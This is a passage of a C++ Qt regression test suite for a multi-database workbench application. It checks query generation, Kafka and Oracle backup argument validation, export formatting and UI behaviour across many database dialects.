        QVERIFY(smallTruncated);
        QVERIFY(clipped.contains(QStringLiteral("JSON")));

        quesail::ConnectionProfile mongoProfile;
        mongoProfile.id = QStringLiteral("mongo-test");
        mongoProfile.name = QStringLiteral("mongo-test");
        mongoProfile.driver = quesail::DatabaseKind::MongoDb;
        QueryPane pane({mongoProfile}, quesail::WorkspaceTabKind::Query);
        pane.setConnectionCapabilities(quesail::DatabaseKind::MongoDb, false);

        auto *viewBar = pane.findChild<QWidget *>(QStringLiteral("mongoViewSwitchBar"));
        auto *btnTable = pane.findChild<QToolButton *>(QStringLiteral("mongoViewTable"));
        auto *btnDoc = pane.findChild<QToolButton *>(QStringLiteral("mongoViewDocument"));
        auto *btnJson = pane.findChild<QToolButton *>(QStringLiteral("mongoViewJson"));
        auto *jsonPanel = pane.findChild<QWidget *>(QStringLiteral("mongoJsonPanel"));
        auto *jsonView = pane.findChild<QPlainTextEdit *>(QStringLiteral("mongoJsonView"));
        QVERIFY(viewBar && btnTable && btnDoc && btnJson && jsonPanel && jsonView);
        QVERIFY(!viewBar->isHidden());

        btnJson->click();
        QVERIFY(btnJson->isChecked());
        QVERIFY(!jsonPanel->isHidden());

        btnTable->click();
        QVERIFY(btnTable->isChecked());
        QVERIFY(jsonPanel->isHidden());
    }

    // P2: Expanded EXPLAIN statement support
    {
        QVERIFY(quesail::supportsExplainStatement(quesail::DatabaseKind::PostgreSQL, QStringLiteral("TABLE")));
        QVERIFY(quesail::supportsExplainStatement(quesail::DatabaseKind::PostgreSQL, QStringLiteral("VALUES")));
        QVERIFY(quesail::supportsExplainStatement(quesail::DatabaseKind::PostgreSQL, QStringLiteral("CREATE"), QStringLiteral("TABLE")));
        QVERIFY(quesail::supportsExplainStatement(quesail::DatabaseKind::PostgreSQL, QStringLiteral("EXECUTE")));
        QVERIFY(quesail::supportsExplainStatement(quesail::DatabaseKind::CockroachDb, QStringLiteral("UPSERT")));
        QVERIFY(!quesail::supportsExplainStatement(quesail::DatabaseKind::MySQL, QStringLiteral("UPSERT")));
        QVERIFY(quesail::supportsExplainStatement(quesail::DatabaseKind::DuckDb, QStringLiteral("CREATE"), QStringLiteral("MATERIALIZED")));
        QVERIFY(quesail::supportsExplainStatement(quesail::DatabaseKind::Oracle, QStringLiteral("CREATE"), QStringLiteral("TABLE")));
        QVERIFY(quesail::supportsExplainStatement(quesail::DatabaseKind::ClickHouse, QStringLiteral("INSERT")));
        QVERIFY(!quesail::supportsExplainStatement(quesail::DatabaseKind::ClickHouse, QStringLiteral("DELETE")));
    }

    // P3: StarRocks / Doris / Trino cross-catalog completion prefix extraction
    {
        const QString sql2 = QStringLiteral("SELECT * FROM hive_catalog.");
        const auto p2 = quesail::extractQualifiedCompletionPrefix(
            sql2, sql2.size(), quesail::sql::Dialect::MySQL);
        QVERIFY(p2.has_value());
        QCOMPARE(p2->qualifiers, QStringList({QStringLiteral("hive_catalog")}));
        QCOMPARE(p2->partial, QString());

        const QString sql3 = QStringLiteral("SELECT * FROM analytics.sales_db.ord");
        const auto p3 = quesail::extractQualifiedCompletionPrefix(
            sql3, sql3.size(), quesail::sql::Dialect::MySQL);
        QVERIFY(p3.has_value());
        QCOMPARE(p3->qualifiers, QStringList({QStringLiteral("analytics"), QStringLiteral("sales_db")}));
        QCOMPARE(p3->partial, QStringLiteral("ord"));
    }

    // P4: Kafka topic creation command parsing and node action visibility
    {
        quesail::ConnectionProfile kafkaProfile;
        kafkaProfile.driver = quesail::DatabaseKind::Kafka;
        kafkaProfile.readOnly = false;

        const QString validCmd = QStringLiteral(
            R"({"operation":"create_topic","topic":"orders.events","partitions":6,"replication_factor":3,"configs":{"cleanup.policy":"compact"},"confirm":"orders.events"})");
        const auto parsed = quesail::parseKafkaCommand(kafkaProfile, validCmd);
        QCOMPARE(parsed.operation, quesail::KafkaCommand::Operation::CreateTopic);
        QCOMPARE(parsed.topic, QStringLiteral("orders.events"));
        QCOMPARE(parsed.partitions, 6);
        QCOMPARE(parsed.replicationFactor, 3);
        QCOMPARE(parsed.configs.value(QStringLiteral("cleanup.policy")), QStringLiteral("compact"));

        kafkaProfile.readOnly = true;
        QVERIFY_THROWS_EXCEPTION(std::runtime_error, quesail::parseKafkaCommand(kafkaProfile, validCmd));

        kafkaProfile.readOnly = false;
        const QString badConfirm = QStringLiteral(
            R"({"operation":"create_topic","topic":"orders.events","confirm":"wrong"})");
        QVERIFY_THROWS_EXCEPTION(std::runtime_error, quesail::parseKafkaCommand(kafkaProfile, badConfirm));

        const QString zeroRf = QStringLiteral(
            R"({"operation":"create_topic","topic":"orders.events","replication_factor":0,"confirm":"orders.events"})");
        QVERIFY_THROWS_EXCEPTION(std::runtime_error, quesail::parseKafkaCommand(kafkaProfile, zeroRf));

        QVERIFY(quesail::nodeActions(QStringLiteral("kafkaTopics"), true, quesail::DatabaseKind::Kafka)
                    .contains(quesail::NodeAction::KafkaCommands));
    }

    // P5: Database copy validation and navigation actions
    {
        quesail::DatabaseCopyPlan validPlan;
        validPlan.sourceProfileId = QStringLiteral("src-1");
        validPlan.sourceDatabase = QStringLiteral("app_db");
        validPlan.targetProfileId = QStringLiteral("src-1");
        validPlan.targetDatabase = QStringLiteral("app_db_copy");
        QVERIFY(quesail::validateDatabaseCopyPlan(validPlan).error.isEmpty());

        auto sameTarget = validPlan;
        sameTarget.targetDatabase = QStringLiteral("APP_DB");
        QVERIFY(!quesail::validateDatabaseCopyPlan(sameTarget).error.isEmpty());

        auto emptyTarget = validPlan;
        emptyTarget.targetDatabase.clear();
        QVERIFY(!quesail::validateDatabaseCopyPlan(emptyTarget).error.isEmpty());

        QVERIFY(quesail::nodeActions(QStringLiteral("database"), true, quesail::DatabaseKind::MySQL)
                    .contains(quesail::NodeAction::CopyDatabase));
        QVERIFY(quesail::nodeActions(QStringLiteral("schema"), true, quesail::DatabaseKind::PostgreSQL)
                    .contains(quesail::NodeAction::CopyDatabase));
        QVERIFY(!quesail::nodeActions(QStringLiteral("table"), true, quesail::DatabaseKind::MySQL)
                    .contains(quesail::NodeAction::CopyDatabase));
    }

    // P6: Oracle expdp quick backup argument construction (safe tokens, no password in CLI args)
    {
        const QStringList args = quesail::buildOracleExpdpArguments(
            QStringLiteral("HR"), QStringLiteral("DATA_PUMP_DIR"), QStringLiteral("hr_backup.dmp"),
            QStringLiteral("hr_backup.log"), 4, true, QStringLiteral("SYSTIMESTAMP"));
        QVERIFY(args.contains(QStringLiteral("SCHEMAS=HR")));
        QVERIFY(args.contains(QStringLiteral("DIRECTORY=DATA_PUMP_DIR")));
        QVERIFY(args.contains(QStringLiteral("DUMPFILE=hr_backup.dmp")));
        QVERIFY(args.contains(QStringLiteral("LOGFILE=hr_backup.log")));
        QVERIFY(args.contains(QStringLiteral("COMPRESSION=ALL")));
        QVERIFY(args.contains(QStringLiteral("PARALLEL=4")));
        QVERIFY(args.contains(QStringLiteral("FLASHBACK_TIME=SYSTIMESTAMP")));
        for (const QString &arg : args)
            QVERIFY(!arg.contains(QStringLiteral("password"), Qt::CaseInsensitive));

        QVERIFY_THROWS_EXCEPTION(
            std::runtime_error,
            quesail::buildOracleExpdpArguments(QStringLiteral("HR=BAD"), QStringLiteral("DIR"),
                                               QStringLiteral("out.dmp")));
    }
}

void WorkbenchRegressionTest::testSprintPBugFixesAndRegressions() {
    // P7: Oracle 11g CONNECT BY / START WITH hierarchical queries bypass ROWNUM wrapper
    {
        const QString connectBySql =
            QStringLiteral("SELECT employee_id, manager_id FROM emp START WITH manager_id IS NULL CONNECT BY PRIOR employee_id = manager_id");
        QVERIFY(quesail::sqlContainsOracleHierarchicalClause(connectBySql));
        QVERIFY(quesail::shouldBypassOracleRownumWrapper(quesail::DatabaseKind::Oracle, connectBySql));
        QVERIFY(quesail::shouldBypassOracleRownumWrapper(quesail::DatabaseKind::OceanBaseOracle, connectBySql));
        QVERIFY(!quesail::shouldBypassOracleRownumWrapper(quesail::DatabaseKind::MySQL, connectBySql));
        QVERIFY(!quesail::shouldBypassOracleRownumWrapper(quesail::DatabaseKind::Oracle,
                                                          QStringLiteral("SELECT * FROM emp")));
    }

    // P8: Redis key search completeness hints (COUNT and max empty-page budget)
    {
        quesail::RedisScanRequest plainReq;
        QCOMPARE(quesail::redisScanCountHint(plainReq), 64);
        QCOMPARE(quesail::redisScanMaxEmptyPages(plainReq), 4);

        quesail::RedisScanRequest patternReq;
        patternReq.pattern = QByteArray("session:*");
        QCOMPARE(quesail::redisScanCountHint(patternReq), 500);
        QCOMPARE(quesail::redisScanMaxEmptyPages(patternReq), 32);

        quesail::RedisScanRequest valueReq;
        valueReq.valueContains = QByteArray("token");
        QCOMPARE(quesail::redisScanCountHint(valueReq), 500);
        QCOMPARE(quesail::redisScanMaxEmptyPages(valueReq), 32);
    }

    // P9: Oracle CLOB chunked reading & >4000-byte SQL INSERT TO_CLOB concatenation
    {
        const QByteArray fullClob = QByteArray(12, 'A') + QByteArray(10, 'B');
        bool truncated = false;
        bool badOffset = false;
        int calls = 0;
        const QByteArray readBack = quesail::readBoundedClobChunks(
            static_cast<quint64>(fullClob.size()), 1024, &truncated,
            [&](quint64 charOffset, quint64 charCount) -> QByteArray {
                ++calls;
                if (charOffset < 1)
                    badOffset = true;
                const int start = static_cast<int>(charOffset - 1);
                const int len = qMin(8, static_cast<int>(charCount));
                return fullClob.mid(start, len);
            });
        QVERIFY(!badOffset);
        QVERIFY(!truncated);
        QCOMPARE(readBack, fullClob);
        QVERIFY(calls >= 2);

        bool cappedTruncated = false;
        const QByteArray capped = quesail::readBoundedClobChunks(
            100, 10, &cappedTruncated,
            [](quint64, quint64 count) { return QByteArray(static_cast<int>(qMin<quint64>(count, 8)), 'Z'); });
        QVERIFY(cappedTruncated);
        QCOMPARE(capped.size(), 10);

        quesail::QueryResult bigClobResult;
        bigClobResult.columns = {QStringLiteral("ID"), QStringLiteral("BODY")};
        QString longText = QStringLiteral("头'尾");
        longText += QString(1600, QChar(0x4E2D)); // 4800 UTF-8 bytes
        longText += QString::fromUtf8("\xF0\x9F\x98\x80"); // 4-byte surrogate pair at end
        bigClobResult.rows = {{1, longText}};
        const QByteArray sqlOut = quesail::exportInsertRows(
            bigClobResult, quesail::DatabaseKind::Oracle, QStringLiteral("HR"), QStringLiteral("DOCS"),
            quesail::cancellation());
        const QString sqlText = QString::fromUtf8(sqlOut);
        QVERIFY(sqlText.contains(QStringLiteral("TO_CLOB('")));
        QVERIFY(sqlText.contains(QStringLiteral("') || TO_CLOB('")));
        QVERIFY(sqlText.contains(QStringLiteral("头''尾")));
        QVERIFY(sqlText.contains(QString::fromUtf8("\xF0\x9F\x98\x80")));
    }

    // P10: HighGo / PostgreSQL partial index WHERE clause parsing with INCLUDE / WITH / TABLESPACE
    {
        quesail::TableObject idx;
        idx.kind = quesail::TableObjectKind::Index;
        idx.name = QStringLiteral("idx_orders_active");
        const QString ddl = QStringLiteral(
            "CREATE INDEX idx_orders_active ON public.orders USING btree (customer_id, created_at DESC) "
            "INCLUDE (total_amount) WITH (fillfactor='80') TABLESPACE pg_default WHERE (deleted_at IS NULL)");
        quesail::parseIndexDefinition(idx, ddl, quesail::DatabaseKind::HighGo);
        QCOMPARE(idx.method, QStringLiteral("btree"));
        QCOMPARE(idx.expression, QStringLiteral("customer_id, created_at DESC"));
        QCOMPARE(idx.predicate, QStringLiteral("(deleted_at IS NULL)"));
    }

    // P11: ClickHouse Float32 filter precision
    {
        QCOMPARE(quesail::clickHouseTypedFilterExpression(QStringLiteral("Float32"), QStringLiteral("?"), QStringLiteral("?")),
                 QStringLiteral("toFloat32(?)"));
        QCOMPARE(quesail::clickHouseTypedFilterExpression(QStringLiteral("Nullable(Float32)"), QStringLiteral("?"), QStringLiteral("?")),
                 QStringLiteral("CAST(toFloat32OrNull(?), ?)"));
        const QString filterSql = quesail::buildQuickFilterSql(
            QStringLiteral("score"), QVariant::fromValue(0.25f),
            quesail::QuickFilterOp::Equals, quesail::DatabaseKind::ClickHouse);
        QCOMPARE(filterSql, QStringLiteral("`score` = toFloat32(0.25)"));
    }

    // P12: PostgreSQL / Cloudberry / HighGo search_path preserves schema ahead of pg_catalog
    {
        for (const auto kind : {quesail::DatabaseKind::PostgreSQL, quesail::DatabaseKind::Cloudberry}) {
            const QString sql = quesail::postgresSchemaSearchPathSql(kind, QStringLiteral("dev"));
            QCOMPARE(sql, QStringLiteral("SET search_path TO \"dev\""));
            QVERIFY(!sql.contains(QStringLiteral("pg_catalog")));
        }
        const QString hgSql = quesail::postgresSchemaSearchPathSql(quesail::DatabaseKind::HighGo, QStringLiteral("dev"));
        QCOMPARE(hgSql, QStringLiteral("SET search_path TO U&\"dev\""));
        QVERIFY(!hgSql.contains(QStringLiteral("pg_catalog")));

        struct SearchPathSpyDb final : quesail::Database {
            QStringList executedSql;
            quesail::QueryResult execute(const QString &sql, quesail::QueryLimits,
                                         const quesail::Cancellation &) override {
                executedSql << sql;
                return {};
            }
            quesail::QueryResult executeBound(const QString &, const QVector<QVariant> &,
                                              quesail::QueryLimits,
                                              const quesail::Cancellation &) override {
                quesail::QueryResult res;
                res.columns = {QStringLiteral("ok")};
                res.rows = {{1}};
                return res;
            }
            QStringList tables() override { return {}; }
            QString serverVersion() override { return QStringLiteral("7.1"); }
        };
        SearchPathSpyDb spyDb;
        quesail::ConnectionProfile gpProfile;
        gpProfile.driver = quesail::DatabaseKind::Cloudberry;
        quesail::applyQuerySchema(spyDb, gpProfile, QStringLiteral("analytics"), quesail::cancellation());
        QCOMPARE(spyDb.executedSql, QStringList({QStringLiteral("SET search_path TO \"analytics\"")}));
    }
}

void WorkbenchRegressionTest::testSprintQFeatures() {
    // Q1 (#16188): Workspace tab user@connection prefix formatting
    {
        QCOMPARE(quesail::ui::WorkspaceTabs::formatConnectionPrefixLabel(
                     QStringLiteral("prod-db"), QStringLiteral("readonly"), true),
                 QStringLiteral("readonly@prod-db"));
        QCOMPARE(quesail::ui::WorkspaceTabs::formatConnectionPrefixLabel(
                     QStringLiteral("prod-db"), QStringLiteral("readonly"), false),
                 QStringLiteral("prod-db"));
        QCOMPARE(quesail::ui::WorkspaceTabs::formatConnectionPrefixLabel(
                     QStringLiteral("readonly@prod-db"), QStringLiteral("readonly"), true),
                 QStringLiteral("readonly@prod-db"));
        QCOMPARE(quesail::ui::WorkspaceTabs::formatConnectionPrefixLabel(
                     QStringLiteral("prod-db"), QString(), true),
                 QStringLiteral("prod-db"));
    }

    // Q2 (#7026): Stronger whole-row & header selection contrast + header highlightSections
    {
        for (const auto &id : {"light", "dark", "light-yellow", "light-green"}) {
            const auto theme = quesail::themeSpecById(QString::fromLatin1(id));
            QWidget dummy;
            quesail::ui::applyTheme(&dummy, theme);
            const auto &ed = theme.editor;
            QVERIFY(!ed.selectionBg.isEmpty() && !ed.selectionFg.isEmpty());
            QVERIFY(dummy.styleSheet().contains(
                QStringLiteral("QHeaderView::section:checked { background:%1; color:%2;")
                    .arg(ed.selectionBg, ed.selectionFg)));
        }

        quesail::ui::ObjectGrid grid;
        ResultModel model;
        grid.setModel(&model);
        configureResultGrid(&grid);
        QVERIFY(grid.verticalHeader()->highlightSections());
        QVERIFY(grid.horizontalHeader()->highlightSections());
    }

    // Q3 (#2101): DataPane table SELECT query generation across dialects and filter expressions
    {
        quesail::CatalogNode tbl;
        tbl.kind = QStringLiteral("table");
        tbl.database = QStringLiteral("app_db");
        tbl.schema = QStringLiteral("public");
        tbl.name = tbl.object = QStringLiteral("users");

        const QString pgSql = quesail::buildTableSelectQuerySql(quesail::DatabaseKind::PostgreSQL, tbl, {}, 100);
        QVERIFY(pgSql.contains(QStringLiteral("SELECT * FROM")));
        QVERIFY(pgSql.endsWith(QStringLiteral("LIMIT 100")));

        const QString filteredSql = quesail::buildTableSelectQuerySql(
            quesail::DatabaseKind::MySQL, tbl, QStringLiteral("active = 1"), 50);
        QVERIFY(filteredSql.contains(QStringLiteral("WHERE (active = 1)")));
        QVERIFY(filteredSql.endsWith(QStringLiteral("LIMIT 50")));

        const QString mssqlSql = quesail::buildTableSelectQuerySql(
            quesail::DatabaseKind::SQLServer, tbl, {}, 25);
        QVERIFY(mssqlSql.startsWith(QStringLiteral("SELECT TOP (25) * FROM")));

        const QString oraSql = quesail::buildTableSelectQuerySql(
            quesail::DatabaseKind::Oracle, tbl, {}, 100);
        QVERIFY(oraSql.endsWith(QStringLiteral("FETCH FIRST 100 ROWS ONLY")));
    }

    // Q4 (#9387): DDL format / raw toggle in Definition QueryPane without dirty state
    {
        quesail::ConnectionProfile pgProfile;
        pgProfile.id = QStringLiteral("pg-ddl-test");
        pgProfile.name = QStringLiteral("PG DDL");
        pgProfile.driver = quesail::DatabaseKind::PostgreSQL;
        QueryPane pane({pgProfile}, quesail::WorkspaceTabKind::Definition);
        pane.setConnectionCapabilities(quesail::DatabaseKind::PostgreSQL, false);

        auto *fmtBtn = pane.findChild<QToolButton *>(QStringLiteral("formatDefinitionDdl"));
        QVERIFY(fmtBtn);
        QVERIFY(!fmtBtn->isHidden());
        QVERIFY(fmtBtn->isCheckable());

        const QString rawDdl = QStringLiteral("CREATE TABLE t (id INT PRIMARY KEY, name VARCHAR(50));");
        pane.editor->setPlainText(rawDdl);
        pane.editor->document()->setModified(false);

        fmtBtn->setChecked(true);
        QVERIFY(!pane.editor->document()->isModified());
        QVERIFY(pane.editor->toPlainText().contains(QLatin1Char('\n')));

        fmtBtn->setChecked(false);
        QCOMPARE(pane.editor->toPlainText(), rawDdl);
        QVERIFY(!pane.editor->document()->isModified());
    }

    // Q5 (#4150): Snippet placeholder expansion and Tab-stop progression in SqlEditor
    {
        const QString snippet = QStringLiteral("SELECT ${2:col} FROM ${1:users} WHERE id = $0;");
        const auto exp = quesail::expandSnippetPlaceholders(snippet);
        QCOMPARE(exp.text, QStringLiteral("SELECT col FROM users WHERE id = ;"));
        QCOMPARE(exp.tabStops.size(), 3);
        QCOMPARE(exp.tabStops.at(0).index, 1);
        QCOMPARE(exp.text.mid(exp.tabStops.at(0).start, exp.tabStops.at(0).length), QStringLiteral("users"));
        QCOMPARE(exp.tabStops.at(1).index, 2);
        QCOMPARE(exp.text.mid(exp.tabStops.at(1).start, exp.tabStops.at(1).length), QStringLiteral("col"));
        QCOMPARE(exp.tabStops.at(2).index, 0);
        QCOMPARE(exp.tabStops.at(2).length, 0);

        SqlEditor editor;
        QVERIFY(editor.insertSnippetWithPlaceholders(snippet));
        QCOMPARE(editor.textCursor().selectedText(), QStringLiteral("users"));
        QVERIFY(editor.advanceSnippetTabStop());
        QCOMPARE(editor.textCursor().selectedText(), QStringLiteral("col"));
        QVERIFY(editor.advanceSnippetTabStop());
        QVERIFY(!editor.textCursor().hasSelection());
        QCOMPARE(editor.textCursor().position(), exp.tabStops.at(2).start);
        QVERIFY(!editor.advanceSnippetTabStop());
    }

    // Q6 (#6007): Redis browser selectAllLoadedKeys skips prefix folder headers
    {
        quesail::ConnectionProfile redisProfile;
        redisProfile.id = QStringLiteral("redis-sel-test");
        redisProfile.name = QStringLiteral("Redis");
        redisProfile.driver = quesail::DatabaseKind::Redis;
        quesail::QueryService service;
        RedisBrowserPane pane(redisProfile, service, [&] { return redisProfile; }, {}, nullptr);

        auto *tree = pane.findChild<QTreeWidget *>(QStringLiteral("redisKeyResults"));
        QVERIFY(tree);
        auto *folder = new QTreeWidgetItem(tree, {QStringLiteral("session:")});
        folder->setData(0, Qt::UserRole + 1, QByteArray("session:"));
        auto *key1 = new QTreeWidgetItem(folder, {QStringLiteral("1")});
        key1->setData(0, Qt::UserRole, QByteArray("session:1"));
        auto *key2 = new QTreeWidgetItem(folder, {QStringLiteral("2")});
        key2->setData(0, Qt::UserRole, QByteArray("session:2"));

        pane.selectAllLoadedKeys();
        QVERIFY(!folder->isSelected());
        QVERIFY(key1->isSelected());
        QVERIFY(key2->isSelected());
    }
}

void WorkbenchRegressionTest::testSprintQBugFixesAndRegressions() {
    // Q7 (#16665): Strip Oracle / SQL*Plus directives while preserving line numbers & string/comment literals
    {
        const QString script = QStringLiteral(
            "SET DEFINE OFF;\n"
            "PROMPT 开始更新表结构\n"
            "REM 忽略注释行\n"
            "SELECT 'PROMPT inside literal' FROM dual;\n"
            "/* PROMPT inside block comment */\n"
            "SELECT 1 FROM dual;");
        QStringList prompts;
        const QString cleaned = quesail::stripOracleSqlPlusDirectives(script, &prompts);
        QCOMPARE(cleaned.count(QLatin1Char('\n')), script.count(QLatin1Char('\n')));
        QCOMPARE(prompts, QStringList({QStringLiteral("开始更新表结构")}));
        QVERIFY(!cleaned.contains(QStringLiteral("SET DEFINE OFF")));
        QVERIFY(!cleaned.contains(QStringLiteral("REM 忽略注释行")));
        QVERIFY(cleaned.contains(QStringLiteral("'PROMPT inside literal'")));
        QVERIFY(cleaned.contains(QStringLiteral("/* PROMPT inside block comment */")));
    }

    // Q8 (#16661): Oracle SDO_GEOMETRY / object column safe projection
    {
        QVERIFY(quesail::isOracleUnsupportedObjectColumnType(QStringLiteral("MDSYS.SDO_GEOMETRY")));
        QVERIFY(quesail::isOracleUnsupportedObjectColumnType(QStringLiteral("SDO_GEOMETRY")));
        QVERIFY(quesail::isOracleUnsupportedObjectColumnType(QStringLiteral("XMLTYPE")));
        QVERIFY(quesail::isOracleUnsupportedObjectColumnType(QStringLiteral("ANYDATA")));
        QVERIFY(!quesail::isOracleUnsupportedObjectColumnType(QStringLiteral("VARCHAR2(64)")));

        quesail::TableColumn geomCol;
        geomCol.name = QStringLiteral("SHAPE");
        geomCol.type = QStringLiteral("MDSYS.SDO_GEOMETRY");
        QCOMPARE(quesail::oracleSafeSelectColumnExpression(geomCol, quesail::DatabaseKind::Oracle),
                 QStringLiteral("CASE WHEN \"SHAPE\" IS NULL THEN NULL ELSE '<MDSYS.SDO_GEOMETRY>' END AS \"SHAPE\""));

        quesail::TableColumn textCol;
        textCol.name = QStringLiteral("NAME");
        textCol.type = QStringLiteral("VARCHAR2(64)");
        QCOMPARE(quesail::oracleSafeSelectColumnExpression(textCol, quesail::DatabaseKind::Oracle),
                 QStringLiteral("\"NAME\""));
    }

    // Q9 (#16745): MongoDB table view unions fields across heterogeneous documents
    {
        quesail::QueryResult raw;
        raw.columns = {QStringLiteral("文档")};
        raw.columnTypes = {QStringLiteral("Extended JSON")};
        raw.rows = {
            {QStringLiteral(R"({"_id":"1","a":"x"})")},
            {QStringLiteral(R"({"_id":"2","b":42})")},
            {QStringLiteral(R"({"_id":"3","a":"y","nested":{"k":1},"extra":true})")},
        };
        const quesail::QueryResult flat = quesail::flattenMongoResultTable(raw);
        QCOMPARE(flat.columns, QStringList({QStringLiteral("_id"), QStringLiteral("a"),
                                            QStringLiteral("b"), QStringLiteral("extra"), QStringLiteral("nested")}));
        QCOMPARE(flat.rows.size(), 3);
        QCOMPARE(flat.rows.at(0).at(0).toString(), QStringLiteral("1"));
        QVERIFY(!flat.rows.at(0).at(2).isValid()); // sparse "b" missing in row 0
        QCOMPARE(flat.rows.at(1).at(2).toInt(), 42);
        QCOMPARE(flat.rows.at(2).at(3).toBool(), true);
        QCOMPARE(flat.rows.at(2).at(4).toString(), QStringLiteral("{\"k\":1}"));
    }

    // Q10a (#16707): HttpJsonTransport preserves HTTPS SNI & Host header over proxy / SSH tunnel
    {
        quesail::ConnectionProfile nacos;
        nacos.driver = quesail::DatabaseKind::Nacos;
        nacos.tls = true;
        nacos.host = QStringLiteral("nacos.example.com");
        nacos.port = 443;
        nacos.transportHost = QStringLiteral("127.0.0.1");
        nacos.transportPort = 18443;
        quesail::native::HttpJsonTransport transport(nacos);
        QCOMPARE(transport.peerVerifyName(), QStringLiteral("nacos.example.com"));
        QCOMPARE(transport.hostHeader(), QByteArray("nacos.example.com"));

        nacos.port = 8443;
        quesail::native::HttpJsonTransport customPortTransport(nacos);
        QCOMPARE(customPortTransport.peerVerifyName(), QStringLiteral("nacos.example.com"));
        QCOMPARE(customPortTransport.hostHeader(), QByteArray("nacos.example.com:8443"));
    }

    // Q10b (#16649): Dameng / Oracle unqualified Ctrl+Click resolution falls back to diagnosticSchema_
    {
        SqlEditor editor;
        editor.setDiagnosticContext(quesail::DatabaseKind::Dameng, {}, QStringLiteral("HR"));
        editor.setPlainText(QStringLiteral("SELECT * FROM EMPLOYEES\nSELECT * FROM \"SYSDBA\".\"ORDERS\""));

        QString schemaOut, objectOut;
        const int empPos = editor.toPlainText().indexOf(QStringLiteral("EMPLOYEES")) + 2;
        QVERIFY(editor.resolveNavigationTarget(empPos, schemaOut, objectOut));
        QCOMPARE(schemaOut, QStringLiteral("HR"));
        QCOMPARE(objectOut, QStringLiteral("EMPLOYEES"));

        const int ordPos = editor.toPlainText().indexOf(QStringLiteral("ORDERS")) + 2;
        QVERIFY(editor.resolveNavigationTarget(ordPos, schemaOut, objectOut));
        QCOMPARE(schemaOut, QStringLiteral("SYSDBA"));
        QCOMPARE(objectOut, QStringLiteral("ORDERS"));
    }
}

void WorkbenchRegressionTest::testSprintRFeatures() {
    // R1 (#16284): Configurable CSV NULL text (default blank, custom NULL / \N)
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        quesail::QueryResult res;
        res.columns = {QStringLiteral("id"), QStringLiteral("name"), QStringLiteral("note")};
        res.rows = {
            {1, QStringLiteral("alice"), QVariant()},
            {2, QVariant(), QStringLiteral("ok")},
        };
        const quesail::TaskContext ctx{quesail::cancellation(), {}};

        const QString defaultCsvPath = dir.filePath(QStringLiteral("default.csv"));
        quesail::exportResultFile(defaultCsvPath, res, quesail::ResultExportFormat::Csv,
                                  quesail::DatabaseKind::PostgreSQL, {}, ctx);
        QFile defaultFile(defaultCsvPath);
        QVERIFY(defaultFile.open(QIODevice::ReadOnly));
        const QString defaultText = QString::fromUtf8(defaultFile.readAll());
        QVERIFY(defaultText.contains(QStringLiteral("\"1\",\"alice\",\r\n")));
        QVERIFY(defaultText.contains(QStringLiteral("\"2\",,\"ok\"\r\n")));
        QVERIFY(!defaultText.contains(QStringLiteral("\\N")));

        const QString nullWordCsvPath = dir.filePath(QStringLiteral("nullword.csv"));
        quesail::ExportOptions nullOpts;
        nullOpts.csvNullText = QStringLiteral("NULL");
        quesail::exportResultFile(nullWordCsvPath, res, quesail::ResultExportFormat::Csv,
                                  quesail::DatabaseKind::PostgreSQL, {}, ctx, {}, false, {}, nullOpts);
        QFile nullWordFile(nullWordCsvPath);
        QVERIFY(nullWordFile.open(QIODevice::ReadOnly));
        const QString nullWordText = QString::fromUtf8(nullWordFile.readAll());
        QVERIFY(nullWordText.contains(QStringLiteral("\"1\",\"alice\",\"NULL\"\r\n")));
        QVERIFY(nullWordText.contains(QStringLiteral("\"2\",\"NULL\",\"ok\"\r\n")));

        const QString pgCopyCsvPath = dir.filePath(QStringLiteral("pgcopy.csv"));
        quesail::ExportOptions backslashNOpts;
        backslashNOpts.csvNullText = QStringLiteral("\\N");
        quesail::exportResultFile(pgCopyCsvPath, res, quesail::ResultExportFormat::Csv,
                                  quesail::DatabaseKind::PostgreSQL, {}, ctx, {}, false, {}, backslashNOpts);
        QFile pgCopyFile(pgCopyCsvPath);
        QVERIFY(pgCopyFile.open(QIODevice::ReadOnly));
        const QString pgCopyText = QString::fromUtf8(pgCopyFile.readAll());
        QVERIFY(pgCopyText.contains(QStringLiteral("\"1\",\"alice\",\"\\N\"\r\n")));
    }

    // R2 (#16228): Overflowed QTabBar horizontal wheel scrolling without switching selection
    {
        QTabBar bar;
        bar.setExpanding(false);
        bar.setUsesScrollButtons(true);
        for (int i = 0; i < 16; ++i)
            bar.addTab(QStringLiteral("Result_Tab_Long_Name_%1").arg(i));
        bar.setCurrentIndex(0);
        bar.resize(220, 32);
        bar.show();
        QApplication::processEvents();

        const int initialFirstTabLeft = bar.tabRect(0).left();
        QWheelEvent scrollRight(
            QPointF(60, 16), QPointF(60, 16), QPoint(0, 0), QPoint(0, -120),
            Qt::NoButton, Qt::NoModifier, Qt::NoScrollPhase, false);
        QVERIFY(quesail::ui::handleTabBarWheelEvent(&bar, &scrollRight));
        QCOMPARE(bar.currentIndex(), 0);
        QVERIFY(bar.tabRect(0).left() <= initialFirstTabLeft);

        QTabBar compactBar;
        compactBar.setUsesScrollButtons(true);
        compactBar.addTab(QStringLiteral("A"));
        compactBar.addTab(QStringLiteral("B"));
        compactBar.resize(400, 32);
        compactBar.show();
        QApplication::processEvents();
        QWheelEvent noOverflow(
            QPointF(20, 16), QPointF(20, 16), QPoint(0, 0), QPoint(0, -120),
            Qt::NoButton, Qt::NoModifier, Qt::NoScrollPhase, false);
        QVERIFY(!quesail::ui::handleTabBarWheelEvent(&compactBar, &noOverflow));
    }

    // R3 (#7349): Import wizard Upsert / Update-by-PK SQL preview + SQLite live Upsert verification
    {
        const QStringList cols{QStringLiteral("id"), QStringLiteral("name"), QStringLiteral("email")};
        const QStringList pkCols{QStringLiteral("id")};
        const QList<QStringList> rows{{QStringLiteral("1"), QStringLiteral("Alice"), QStringLiteral("a@example.com")}};

        const QString mysqlUpsert = ImportWizardDialog::buildInsertPreviewSql(
            quesail::DatabaseKind::MySQL, QStringLiteral("app"), QStringLiteral("users"),
            cols, rows, true, false, 10,
            ImportWizardDialog::ImportConflictMode::UpsertByPrimaryKey, pkCols);
        QVERIFY(mysqlUpsert.contains(QStringLiteral("ON DUPLICATE KEY UPDATE")));
        QVERIFY(mysqlUpsert.contains(QStringLiteral("`name` = VALUES(`name`)")));
        QVERIFY(mysqlUpsert.contains(QStringLiteral("`email` = VALUES(`email`)")));

        const QString pgUpsert = ImportWizardDialog::buildInsertPreviewSql(
            quesail::DatabaseKind::PostgreSQL, QStringLiteral("public"), QStringLiteral("users"),
            cols, rows, true, false, 10,
